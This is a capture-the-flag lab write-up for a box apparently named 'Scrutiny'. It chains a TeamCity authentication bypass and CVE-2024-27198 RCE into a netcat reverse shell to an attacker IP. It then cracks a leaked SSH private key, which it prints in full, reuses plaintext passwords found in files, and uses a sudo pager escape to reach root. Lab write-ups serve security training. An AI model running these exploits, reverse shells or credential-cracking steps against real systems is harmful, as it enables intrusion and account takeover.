# Scrutiny

## Initial access

Ran an automated enumeration scan against the target host.

```
sudo autorecon 192.168.236.91
```

Open ports discovered:

- **22** — SSH (OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0))
- **25** — SMTP (Postfix smtpd)
  - `root` user found via VRFY enumeration
- **80** — HTTP (nginx 1.18.0 (Ubuntu))
  - Additional webpages:
    - `http://192.168.236.91/work.html`
    - `http://192.168.236.91/about.html`
    - `http://192.168.236.91/category.html`
    - `http://192.168.236.91/images/`
    - `http://192.168.236.91/css/`
    - `http://192.168.236.91/js/`

Enumerated SMTP for user enumeration using the VRFY command:

```
smtp-user-enum -M VRFY -U /usr/share/wordlists/seclists/Usernames/Names/names.txt -t 192.168.236.91
...
192.168.236.91: bin exists
192.168.236.91: finance exists
192.168.236.91: irc exists
192.168.236.91: mail exists
192.168.236.91: man exists
192.168.236.91: root exists
192.168.236.91: sys exists
```

Explored `http://192.168.236.91`, which contained a login page redirecting to `https://teams.onlyrands.com/`. Added `onlyrands.com` and `teams.onlyrands.com` to `/etc/hosts` to resolve the hostname:

```
192.168.236.91  onlyrands.com teams.onlyrands.com
```

Navigated to `https://teams.onlyrands.com/`, which was running **TeamCity version 2023.05.4**.

Searched for known vulnerabilities affecting this version of TeamCity:

```
searchsploit teamcity
----------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                     |  Path
----------------------------------------------------------------------------------- ---------------------------------
JetBrains TeamCity 2018.2.4 - Remote Code Execution                                | java/remote/47891.txt
JetBrains TeamCity 2023.05.3 - Remote Code Execution (RCE)                         | java/remote/51884.py
JetBrains TeamCity 2023.11.4 - Authentication Bypass                               | multiple/webapps/52411.py
TeamCity < 9.0.2 - Disabled Registration Bypass                                    | multiple/remote/46514.js
TeamCity Agent - XML-RPC Command Execution (Metasploit)                            | multiple/remote/45917.rb
TeamCity Agent XML-RPC 10.0 - Remote Code Execution                                | php/webapps/48201.py
----------------------------------------------------------------------------------- ---------------------------------
```

Target was vulnerable to the authentication bypass exploit (searchsploit ID 52411). Downloaded and executed the script:

```
searchsploit -m 52411

python3 52411.py --url http://teams.onlyrands.com -v
...
[*] Checking target: http://teams.onlyrands.com
[+] Target is reachable
[*] Targeting: http://teams.onlyrands.com/idontexist?jsp=/app/rest/users;.jsp
[DEBUG] Payload: {"username": "ibrahimsql", "password": "ibrahimsql", "email": "ibrahimsql@exploit.local", "roles": {"role": [{"roleId": "SYSTEM_ADMIN", "scope": "g"}]}}
[*] Attempting authentication bypass...
[DEBUG] Status: 200
[DEBUG] Response: {"username":"ibrahimsql","id":21,"email":"ibrahimsql@exploit.local","href":"/app/rest/users/id:21","properties":{"property":[{"name":"addTriggeredBuildToFavorites","value":"true"},{"name":"plugin:vcs:
[+] Exploit successful!

[SUCCESS] Admin user created!
==================================================
Username: ibrahimsql
Password: ibrahimsql
Logged in URL: http://teams.onlyrands.com/login.html
==================================================
[+] Exploit completed!
```

Logged in as the newly created admin user (`ibrahimsql:ibrahimsql`) at `http://teams.onlyrands.com/login.html`.

Researched methods for obtaining a reverse shell through TeamCity. Found a write-up documenting exploitation of CVE-2024-27198 and CVE-2024-27199 for remote code execution: <https://www.vicarius.io/vsociety/posts/teamcity-auth-bypass-to-rce-cve-2024-27198-and-cve-2024-27199>. A proof-of-concept script was available at <https://github.com/W01fh4cker/CVE-2024-27198-RCE>.

Downloaded and executed the RCE script:

```
wget https://raw.githubusercontent.com/W01fh4cker/CVE-2024-27198-RCE/refs/heads/main/CVE-2024-27198-RCE.py

python3 CVE-2024-27198-RCE.py -t http://teams.onlyrands.com
...
[+] User added successfully, username: 1uvho9hv, password: 5oTRvx5zM8, user ID: 23
[+] The target operating system version is linux
[+] Please start executing commands freely! Type <quit> to end command execution
command > whoami
[-] Match failed. Response text:
Responding with error, status code: 400 (Bad Request).
Details: jetbrains.buildServer.server.rest.errors.BadRequestException: This server is not configured to allow process debug launch via "rest.debug.processes.enable" internal property
Invalid request. Please check the request URL and data are correct.
```

The error indicated that TeamCity disables arbitrary process execution via the `/app/rest/debug/processes` REST API endpoint by default. Research showed that `rest.debug.processes.enable=true` must be explicitly set in TeamCity's `internal.properties` file. This can be enabled via the TeamCity web UI under **Administration > Diagnostics > Internal Properties**.

Enabled debug mode through the TeamCity admin panel, then re-ran the RCE script:

```
python3 CVE-2024-27198-RCE.py -t http://teams.onlyrands.com
...
[+] User added successfully, username: pjgwwuse, password: H1TyolLI20, user ID: 39
[+] The target operating system version is linux
[+] Please start executing commands freely! Type <quit> to end command execution
command > whoami
git
```

Obtained a shell as the `git` user. Stabilized with a reverse shell and caught it with `penelope`:

```
command > busybox nc 192.168.45.208 80 -e bash

# penelope
git@onlyrands:~/software/TeamCity/bin$ whoami
git
```

Retrieved the `local.txt` flag:

```
git@onlyrands:~/software/TeamCity/bin$ find / -name local.txt 2>/dev/null
/srv/git/local.txt

git@onlyrands:~/software/TeamCity/bin$ cat /srv/git/local.txt
34a6e228bc433ccebbd410e6d7f064f2
```

## Privilege escalation

Uploaded `linpeas.sh` to the target for privilege escalation enumeration. Set up a Python HTTP server on the attacking machine and downloaded the script:

```
# Attacking machine
python3 -m http.server 443

ip a
inet 192.168.45.208/24

# Target
git@onlyrands:~/software/TeamCity/bin$ cd /tmp
git@onlyrands:/tmp$ which wget
/usr/bin/wget

git@onlyrands:/tmp$ wget http://192.168.45.208:443/linux/enum/linpeas.sh
```

An initial attempt to connect on port 9001 failed, so the HTTP server was served on port 443 instead, which succeeded.

Ran `linpeas.sh` and examined the output for privilege escalation vectors:

```
git@onlyrands:/tmp$ chmod +x linpeas.sh
git@onlyrands:/tmp$ ./linpeas.sh
```

Key findings included a list of users with console access and files configured with ACLs (Access Control Lists), which provided useful context for lateral movement between user accounts.

Browsed back to the TeamCity diff view at `http://teams.onlyrands.com/diffView.html?id=2&vcsFileName=id_rsa&personal=false` and found `marcot`'s SSH private key (`id_rsa`) that had been committed and subsequently deleted in a build commit. Extracted the key:

```
-----BEGIN OPENSSH PRIVATE KEY-----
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
9EHV94yVIeYQzmagUFXqPqFVMSM=
-----END OPENSSH PRIVATE KEY-----

```

Attempted to SSH in as `marcot` using the extracted key, but the key was passphrase-protected:

```
ssh marcot@192.168.236.91 -i id_rsa
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
marcot@192.168.236.91's password:
```

Used `ssh2john` (included with John the Ripper) to extract a hash from the private key, then cracked the passphrase with `rockyou.txt`:

```
ssh2john id_rsa > ssh_hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt ssh_hash.txt
...
cheer            (id_rsa)
```

Logged in as `marcot` via SSH using the cracked passphrase:

```
ssh marcot@192.168.236.91 -i id_rsa
marcot@192.168.236.91's password: cheer
...
You have mail.

marcot@onlyrands:~$ whoami
marcot
```

The login message indicated new mail was available. Found mail and home directory paths for `marcot`:

```
marcot@onlyrands:~$ find / -name marcot 2>/dev/null
/var/mail/marcot
/home/freelancers/marcot
```

Read the mail file, which contained a message from a former employee:

```
marcot@onlyrands:~$ cat /var/mail/marcot
From matthewa@onlyrands.com  Fri Jun  7 09:33:48 2024
Return-Path: <matthewa@onlyrands.com>
X-Original-To: marcot@onlyrands.com
Delivered-To: marcot@onlyrands.com
Received: by onlyrands.com (Postfix, from userid 1010)
        id E8D713650; Fri,  7 Jun 2024 09:33:48 +0000 (UTC)
From: matthewa@onlyrands.com
To: marcot@onlyrands.com
Subject: Goodbye, best friend
Date: Fri, 18 Feb 2022 08:43:11 (UTC)
MIME-Version: 1.0
Content-Type: text/plain; charset="UTF-8"
Content-Transfer-Encoding: 8bit
Message-Id: <20240607093348.E8D713650@onlyrands.com>

Marco,

Dach, the imbecile, forgot to disable my access, so you can login using my account. The password is "IdealismEngineAshen476" (without the quotation marcot).

I've left you a parting gift--your eyes only.
I'm gonna miss you, pal. Catch you on the flip side.

Sincerely,
Matthew A.
```

The email from former employee `matthewa` contained credentials and a hint about a hidden file. Used the credentials to switch to `matthewa`:

```
marcot@onlyrands:~$ su matthewa
Password: IdealismEngineAshen476

matthewa@onlyrands:/home/freelancers/marcot$ whoami
matthewa
```

Listed the home directory and found a hidden file `.~`:

```
matthewa@onlyrands:/home/freelancers/marcot$ cd ~
matthewa@onlyrands:~$ ls -al
total 52
drwxrwx---+ 4 matthewa freelancers 4096 Nov 30 11:43 .
drwxrwxr-x+ 7 root     root        4096 Jun  7  2024 ..
-r--------+ 1 matthewa freelancers  120 Jun  7  2024 .~
-rw-rwxr--+ 1 matthewa freelancers  220 Jun  7  2024 .bash_logout
-rw-rwxr--+ 1 matthewa freelancers 3790 Jun  7  2024 .bashrc
-rw-rw----+ 1 matthewa freelancers  119 Jun  7  2024 .gitconfig
drwx------+ 3 matthewa freelancers 4096 Nov 30 11:43 .gnupg
-rw-rwxr--+ 1 matthewa freelancers  807 Jun  7  2024 .profile
drwxrwx---+ 3 matthewa freelancers 4096 Jun  7  2024 work
```

Read the hidden file, which contained a password for `briand` (Brian Dach):

```
matthewa@onlyrands:~$ cat .~
Dach's password is "RefriedScabbedWasting502". I saw it once when he had to use my terminal to check TeamCity's status.
```

Switched to `briand`:

```
matthewa@onlyrands:~$ su briand
Password: RefriedScabbedWasting502

briand@onlyrands:/home/freelancers/matthewa$ whoami
briand
```

Checked sudo privileges and found that `briand` could run `systemctl` to check the TeamCity service status as root without a password:

```
briand@onlyrands:/home/freelancers/matthewa$ sudo -l
...
User briand may run the following commands on onlyrands:
    (root) NOPASSWD: /usr/bin/systemctl status teamcity-server.service
```

Exploited the `systemctl status` command to gain a root shell. The `systemctl status` command uses `less` as its pager, which allows arbitrary command execution via the `!` shell escape:

```
briand@onlyrands:/home/freelancers/matthewa$ sudo /usr/bin/systemctl status teamcity-server.service

!/bin/bash

root@onlyrands:/home/freelancers/matthewa# whoami
root
```

Retrieved the `proof.txt` flag:

```
root@onlyrands:/home/freelancers/matthewa# cd ~
root@onlyrands:~# cat proof.txt
1ac29dd07cab8adbd743228ade6fd4eb
```
